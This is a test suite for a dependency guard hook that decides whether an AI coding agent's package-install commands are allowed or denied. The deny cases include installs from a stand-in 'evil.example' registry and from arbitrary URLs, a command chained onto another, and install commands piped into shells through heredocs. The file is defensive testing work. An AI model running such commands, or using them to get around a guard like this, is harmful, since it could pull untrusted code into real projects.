// Boundary suite for the Claude Code dependency guard without an allowlist: lockfile-changing installs need
// --package-lock-only and --ignore-scripts; non-registry sources and global installs stay denied.
import assert from 'node:assert/strict';
import { chmod, mkdir, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { test } from 'node:test';
import { bash, decide, json, project, put, writeCargo, writeNpm } from './deps-fake.ts';

async function npmProject(): Promise<string> {
  const dir = await project();
  await writeNpm(dir, { 'left-pad': '^1.3.0' }, { 'left-pad': '1.3.0' });
  return dir;
}

test('guard: installs that change the lockfile need --package-lock-only and --ignore-scripts', async () => {
  const dir = await npmProject();
  for (const cmd of [
    'npm i left-pad',
    'npm install --save-dev is-odd@1.0.0',
    'npm add @scope/thing@^2',
    'npm update',
    'npm update left-pad',
    'npm i is-odd --package-lock-only',
    'npm i is-odd --ignore-scripts',
    'pnpm add is-odd',
    'pnpm update',
    'yarn add is-odd',
    'yarn up is-odd',
    'bun add is-odd',
    'bun update',
  ]) {
    assert.equal(await bash(dir, cmd), 'deny', cmd);
  }
  const { reason } = await decide(dir, { tool_name: 'Bash', tool_input: { command: 'npm i is-odd' } });
  assert.match(reason, /--package-lock-only --ignore-scripts/);
  assert.match(reason, /verbs\/audit/);
  assert.match(reason, /npm ci/);
  for (const cmd of [
    'npm i is-odd --package-lock-only --ignore-scripts',
    'npm install --ignore-scripts --package-lock-only -D @scope/thing@^2',
    'npm update left-pad --package-lock-only --ignore-scripts',
    'pnpm add is-odd --lockfile-only --ignore-scripts',
    'bun add is-odd --lockfile-only --ignore-scripts',
  ]) {
    assert.equal(await bash(dir, cmd), 'allow', cmd);
  }
});

test('guard: a bare install is allowed only while the lockfile matches package.json', async () => {
  const dir = await npmProject();
  for (const cmd of [
    'npm ci',
    'npm install',
    'npm i',
    'pnpm install --frozen-lockfile',
    'yarn install --immutable',
    'npm test',
    'git status',
  ]) {
    assert.equal(await bash(dir, cmd), 'allow', cmd);
  }
  await put(dir, 'package.json', json({ name: 'p', version: '1.0.0', dependencies: { 'left-pad': '^1.3.0', 'is-odd': '^1.0.0' } }));
  for (const cmd of ['npm install', 'npm i', 'pnpm install', 'yarn', 'yarn install', 'bun install']) {
    assert.equal(await bash(dir, cmd), 'deny', cmd);
  }
  assert.equal(await bash(dir, 'npm install --package-lock-only --ignore-scripts'), 'allow');
  assert.equal(await bash(dir, 'npm ci'), 'allow', 'npm ci never changes the lockfile');
});

test('guard: non-registry specs, global installs and --registry stay denied with the lock-only flags', async () => {
  const dir = await npmProject();
  const flags = '--package-lock-only --ignore-scripts';
  for (const cmd of [
    `npm i github:someone/left-pad ${flags}`,
    `npm i https://example.com/left-pad.tgz ${flags}`,
    `npm i -g left-pad ${flags}`,
    `npm install --global left-pad ${flags}`,
    `npm i left-pad --registry https://evil.example ${flags}`,
    `ls && npm i git+ssh://x/y.git ${flags}; echo done`,
  ]) {
    assert.equal(await bash(dir, cmd), 'deny', cmd);
  }
  assert.equal(await bash(dir, 'echo "npm i is-odd"'), 'allow');
});

test('guard: package runs need an installed binary or a lockfile entry', async () => {
  const dir = await npmProject();
  for (const cmd of ['npx cowsay hi', 'npm exec -- cowsay hi', 'pnpm dlx cowsay', 'yarn dlx cowsay', 'bunx cowsay', 'npx -c "npm i x"']) {
    assert.equal(await bash(dir, cmd), 'deny', cmd);
  }
  const { reason } = await decide(dir, { tool_name: 'Bash', tool_input: { command: 'npx cowsay hi' } });
  assert.match(reason, /--package-lock-only --ignore-scripts/);
  assert.equal(await bash(dir, 'npx left-pad'), 'allow', 'in the lockfile');
  assert.equal(await bash(dir, 'npx -p left-pad pad'), 'allow');
  await mkdir(join(dir, 'node_modules/.bin'), { recursive: true });
  await writeFile(join(dir, 'node_modules/.bin/cowsay'), '#!/bin/sh\n');
  await chmod(join(dir, 'node_modules/.bin/cowsay'), 0o755);
  assert.equal(await bash(dir, 'npx cowsay hi'), 'allow', 'installed binary');
});

test('guard: cargo add is allowed for registry crates; sources and global installs are denied', async () => {
  const dir = await project();
  await writeCargo(dir, { serde: '1' }, { serde: '1.0.210' });
  for (const cmd of ['cargo add rand', 'cargo add -F derive serde', 'cargo +nightly add serde@1', 'cargo build', 'cargo install --list']) {
    assert.equal(await bash(dir, cmd), 'allow', cmd);
  }
  for (const cmd of [
    'cargo add serde --git https://github.com/serde-rs/serde',
    'cargo add --path ../serde serde',
    'cargo add serde --registry other',
    'cargo install ripgrep',
  ]) {
    assert.equal(await bash(dir, cmd), 'deny', cmd);
  }
});

test('guard: manifest edits are denied only for non-registry sources', async () => {
  const dir = await project();
  await writeCargo(dir, { serde: '1' }, { serde: '1.0.210' });
  await put(dir, 'package.json', '{\n  "name": "p",\n  "dependencies": {\n    "zod": "^4.0.0"\n  }\n}\n');
  const edit = async (rel: string, old_string: string, new_string: string) =>
    (await decide(dir, { tool_name: 'Edit', tool_input: { file_path: join(dir, rel), old_string, new_string } })).decision;
  assert.equal(await edit('Cargo.toml', 'serde = "1"\n', 'serde = "1"\nrand = "0.8"\n'), 'allow');
  assert.equal(await edit('Cargo.toml', 'serde = "1"\n', 'serde = { git = "https://github.com/serde-rs/serde" }\n'), 'deny');
  assert.equal(await edit('package.json', '"zod": "^4.0.0"', '"zod": "^4.0.0",\n    "left-pad": "^1.3.0"'), 'allow');
  assert.equal(await edit('package.json', '"zod": "^4.0.0"', '"zod": "github:colinhacks/zod"'), 'deny');
});

test('guard: redirections are not package names', async () => {
  const dir = await npmProject();
  for (const cmd of ['npm install 2>&1', 'npm i >out.txt 2>&1', 'npm install 2> /dev/null | tail -5', 'npm ci &>log.txt', 'npm i <input']) {
    assert.equal(await bash(dir, cmd), 'allow', cmd);
  }
  assert.equal(await bash(dir, 'npm i is-odd 2>&1'), 'deny');
});

test('guard: heredoc bodies are data unless a shell reads them', async () => {
  const dir = await npmProject();
  const doc = "cat > notes.md <<'EOF'\nTo add a package run: npm install is-odd\nnpx cowsay hi\nEOF\ngit status";
  assert.equal(await bash(dir, doc), 'allow');
  assert.equal(await bash(dir, 'cat <<-EOF > x.md\n\tnpm i is-odd\n\tEOF'), 'allow');
  assert.equal(await bash(dir, "cat > notes.md <<'EOF'\nnothing\nEOF\nnpm i is-odd"), 'deny', 'commands after the body are checked');
  for (const sh of ['sh', 'bash', 'zsh']) {
    assert.equal(await bash(dir, `${sh} <<EOF\nnpm install is-odd\nEOF`), 'deny', sh);
  }
  assert.equal(await bash(dir, 'bash -s <<"EOF"\necho hi\nEOF'), 'allow');
});
